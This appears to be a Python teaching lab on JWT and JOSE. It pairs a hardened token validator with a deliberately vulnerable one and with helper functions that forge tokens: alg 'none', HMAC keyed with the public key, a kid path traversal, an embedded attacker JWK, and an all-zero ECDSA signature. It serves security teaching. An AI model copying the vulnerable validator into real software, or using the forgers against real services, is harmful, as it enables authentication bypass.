"""Lab 38 — JWT and JOSE: build, validate and break (Chapter 12A).

Teaching code. Signing, verification and encryption are delegated to maintained libraries (PyJWT on top of
`cryptography`, and joserfc for JWE). The only hand-written verifier is VulnerableValidator, which is
deliberately vulnerable — laboratory use only.
"""
import base64
import hashlib
import hmac
import json

import jwt  # PyJWT
from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import encode_dss_signature
from joserfc import jwe
from joserfc.jwk import ECKey


class TokenError(Exception):
    """Raised with the reason a token was refused."""


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_decode(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def new_ec_key():
    """A throw-away P-256 key pair, generated per run (illustrative; never a real credential)."""
    return ec.generate_private_key(ec.SECP256R1())


def public_jwk(private_key, kid: str) -> dict:
    nums = private_key.public_key().public_numbers()
    return {"kty": "EC", "crv": "P-256", "kid": kid, "alg": "ES256", "use": "sig",
            "x": b64u(nums.x.to_bytes(32, "big")), "y": b64u(nums.y.to_bytes(32, "big"))}


def jwk_thumbprint(jwk: dict) -> str:
    """RFC 7638: SHA-256 over the required members only, in lexicographic order, without whitespace."""
    required = {"EC": ("crv", "kty", "x", "y"), "RSA": ("e", "kty", "n"), "OKP": ("crv", "kty", "x")}[jwk["kty"]]
    canonical = json.dumps({k: jwk[k] for k in required}, separators=(",", ":"), sort_keys=True)
    return b64u(hashlib.sha256(canonical.encode()).digest())


class Issuer:
    """Signs JWTs with ES256 and publishes a JWK Set."""

    def __init__(self, iss: str, kid: str = "k1"):
        self.iss, self.kid, self.key = iss, kid, new_ec_key()

    def jwks(self) -> dict:
        return {"keys": [public_jwk(self.key, self.kid)]}

    def sign(self, claims: dict, typ: str) -> str:
        return jwt.encode({"iss": self.iss, **claims}, self.key, algorithm="ES256", headers={"kid": self.kid, "typ": typ})


class JwtValidator:
    """Hardened validation, in the order of Section 12A.4.6."""

    MAX_LIFETIME = 3600  # seconds; illustrative policy for access tokens

    def __init__(self, issuer: str, audience: str, jwks: dict, typ: str, leeway: int = 60):
        self.issuer, self.audience, self.typ, self.leeway = issuer, audience, typ.lower(), leeway
        # Each key is bound to exactly one algorithm when it is loaded; the token header never chooses.
        self.keys = {k["kid"]: (k["alg"], jwt.PyJWK(k).key) for k in jwks["keys"]}

    def validate(self, token: str, now: float) -> dict:
        if token.count(".") != 2:
            raise TokenError("not a JWS compact serialization (JWE or malformed)")
        try:
            header = jwt.get_unverified_header(token)  # used ONLY to select a local key
        except jwt.PyJWTError as exc:
            raise TokenError(f"malformed header: {exc}") from exc
        for member in ("jku", "x5u", "jwk", "x5c"):
            if member in header:
                raise TokenError(f"header '{member}' refused: keys come from configuration, not from the token")
        if header.get("crit"):
            raise TokenError("unsupported critical header parameters")
        entry = self.keys.get(header.get("kid"))
        if entry is None:
            raise TokenError("unknown kid")
        alg, key = entry
        if header.get("alg") != alg:
            raise TokenError(f"alg {header.get('alg')!r} is not the algorithm bound to this key")
        if str(header.get("typ", "")).lower().removeprefix("application/") != self.typ:
            raise TokenError(f"typ {header.get('typ')!r} refused: expected {self.typ}")
        try:
            claims = jwt.decode(token, key, algorithms=[alg], audience=self.audience, issuer=self.issuer,
                                options={"require": ["iss", "aud", "exp", "iat", "sub"],
                                         "verify_exp": False, "verify_nbf": False, "verify_iat": False})
        except jwt.InvalidSignatureError as exc:
            raise TokenError("signature invalid") from exc
        except jwt.PyJWTError as exc:
            raise TokenError(f"claims invalid: {exc}") from exc
        # PyJWT's own time checks are off (the lab applies its own leeway and lifetime rule), so its numeric-type
        # checks are off too: a string or boolean exp/iat/nbf must be refused here, not raise TypeError below.
        for name in ("exp", "iat", "nbf"):
            v = claims.get(name, 0)
            if isinstance(v, bool) or not isinstance(v, (int, float)):
                raise TokenError(f"claims invalid: {name} is not a NumericDate")
        if now > claims["exp"] + self.leeway:
            raise TokenError("expired")
        if claims.get("nbf", 0) > now + self.leeway or claims["iat"] > now + self.leeway:
            raise TokenError("not yet valid")
        if claims["exp"] - claims["iat"] > self.MAX_LIFETIME:
            raise TokenError("lifetime exceeds policy")
        return claims


def encrypt_for(recipient: ECKey, plaintext: bytes) -> str:
    """JWE compact: ECDH-ES+A256KW key agreement, A256GCM content encryption."""
    return jwe.encrypt_compact({"alg": "ECDH-ES+A256KW", "enc": "A256GCM", "cty": "JWT"}, plaintext, recipient)


def decrypt(recipient: ECKey, token: str) -> bytes:
    try:
        return jwe.decrypt_compact(token, recipient, algorithms=["ECDH-ES+A256KW", "A256GCM"]).plaintext
    except Exception as exc:  # joserfc raises several error types; all mean "refuse"
        raise TokenError(f"JWE refused: {type(exc).__name__}") from exc


# ---------------------------------------------------------------------------------------------------------
# Deliberately vulnerable — laboratory use only. Every flaw below has appeared in real libraries.
# ---------------------------------------------------------------------------------------------------------
class VulnerableValidator:
    def __init__(self, jwks: dict, key_files: dict):
        self.jwks = {k["kid"]: k for k in jwks["keys"]}
        self.key_files = key_files  # kid -> HMAC secret, "looked up by path" (simulated)

    def validate(self, token: str) -> dict:
        h64, p64, s64 = token.split(".")
        header, claims, sig = json.loads(b64u_decode(h64)), json.loads(b64u_decode(p64)), b64u_decode(s64)
        signing_input = f"{h64}.{p64}".encode()
        alg = header["alg"]                                   # FLAW 1: the token chooses the algorithm
        if alg == "none":                                     # FLAW 2: unsecured JWTs accepted
            return claims
        if alg == "HS256":
            if header.get("kid") in self.jwks:                # FLAW 3: public key reused as an HMAC secret
                secret = json.dumps(self.jwks[header["kid"]], sort_keys=True).encode()
            else:                                             # FLAW 4: kid used as a path; missing file = empty key
                secret = self.key_files.get(header.get("kid"), b"")
            if hmac.compare_digest(hmac.new(secret, signing_input, hashlib.sha256).digest(), sig):
                return claims
            raise TokenError("bad HMAC")
        jwk = header.get("jwk") or self.jwks[header["kid"]]   # FLAW 5: key embedded in the token trusted
        pub = jwt.PyJWK(jwk).key
        r, s = int.from_bytes(sig[:32], "big"), int.from_bytes(sig[32:], "big")
        try:
            pub.verify(encode_dss_signature(r, s), signing_input, ec.ECDSA(hashes.SHA256()))
        except InvalidSignature as exc:
            raise TokenError("bad signature") from exc
        return claims                                         # FLAW 6: no typ, iss, aud or time checks


# Attack helpers (forge tokens against the vulnerable validator; the hardened one must refuse them all).
def _compact(header: dict, claims: dict, sig: bytes = b"") -> str:
    enc = lambda o: b64u(json.dumps(o, separators=(",", ":")).encode())  # noqa: E731
    return f"{enc(header)}.{enc(claims)}.{b64u(sig)}"


def forge_none(claims: dict, kid: str) -> str:
    return _compact({"alg": "none", "kid": kid, "typ": "at+jwt"}, claims)


def forge_hs_with_public_key(claims: dict, jwk: dict) -> str:
    secret = json.dumps(jwk, sort_keys=True).encode()
    head = {"alg": "HS256", "kid": jwk["kid"], "typ": "at+jwt"}
    unsigned = _compact(head, claims)[:-1]
    return unsigned + "." + b64u(hmac.new(secret, unsigned.encode(), hashlib.sha256).digest())


def forge_kid_path(claims: dict) -> str:
    head = {"alg": "HS256", "kid": "../../../../dev/null", "typ": "at+jwt"}
    unsigned = _compact(head, claims)[:-1]
    return unsigned + "." + b64u(hmac.new(b"", unsigned.encode(), hashlib.sha256).digest())


def forge_embedded_jwk(claims: dict, kid: str) -> str:
    attacker = new_ec_key()
    return jwt.encode(claims, attacker, algorithm="ES256", headers={"kid": kid, "typ": "at+jwt", "jwk": public_jwk(attacker, kid)})


def forge_zero_signature(claims: dict, kid: str) -> str:
    """The CVE-2022-21449 shape: an ECDSA signature with r = s = 0."""
    return _compact({"alg": "ES256", "kid": kid, "typ": "at+jwt"}, claims, bytes(64))

